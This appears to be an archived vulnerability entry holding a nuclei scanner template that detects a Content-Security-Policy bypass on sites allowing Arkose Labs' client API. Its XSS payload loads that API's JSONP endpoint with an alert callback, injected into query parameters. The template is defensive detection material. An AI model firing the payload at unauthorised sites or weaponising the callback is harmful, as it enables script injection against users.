---
title: 'arkoselabs-client-api-csp-bypass: Content-Security-Policy Bypass - Arkose Labs Client API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: arkoselabs client api
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/arkoselabs-client-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/FKPU_7Bhav-WY5WQKjKOtYenb-ZZonJCBBCa9ZaG_p4B6Qlnuu6yK5wskgAFXQUaaphBB-3VuhZucqoLETsrPV2QoKienm8f4eamvQLKUV7Y8xw8bDj6APslVyQULzuyDMwxkDI
references:
- https://github.com/renniepak/CSPBypass
- https://cspbypass.com/
- https://feedly.com/cve/CVE-2024-9193
- https://developer.arkoselabs.com/docs/arkose-labs-api-guide
- https://feedly.com/cve/CVE-2023-47248
---

# arkoselabs-client-api-csp-bypass: Content-Security-Policy Bypass - Arkose Labs Client API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/FKPU_7Bhav-WY5WQKjKOtYenb-ZZonJCBBCa9ZaG_p4B6Qlnuu6yK5wskgAFXQUaaphBB-3VuhZucqoLETsrPV2QoKienm8f4eamvQLKUV7Y8xw8bDj6APslVyQULzuyDMwxkDI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：arkoselabs client api
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: arkoselabs-client-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - Arkose Labs Client API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,arkoselabs-client-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "arkoselabs.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: arkoselabs_client_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://client-api.arkoselabs.com/fc/a/?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "arkoselabs_client_api_csp_xss == true"
# digest: 490a0046304402206752284123ad5cbb5a50de53c4320066df06df2ba5727c49dd19ca084ebc06e702202a482e7bcc2ab9d2b6242fdc2652555d964312f7d52b5e5c20ccd90ffb11bbe6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_arkoselabs-client-api-csp-bypass-content-security-policy-bypass-arkose-labs-client-api.yaml`](../../pocs/2025/2025_arkoselabs-client-api-csp-bypass-content-security-policy-bypass-arkose-labs-client-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/arkoselabs-client-api-csp-bypass.yaml
- https://github.com/renniepak/CSPBypass
- https://cspbypass.com/
- https://feedly.com/cve/CVE-2024-9193
- https://developer.arkoselabs.com/docs/arkose-labs-api-guide
- https://feedly.com/cve/CVE-2023-47248
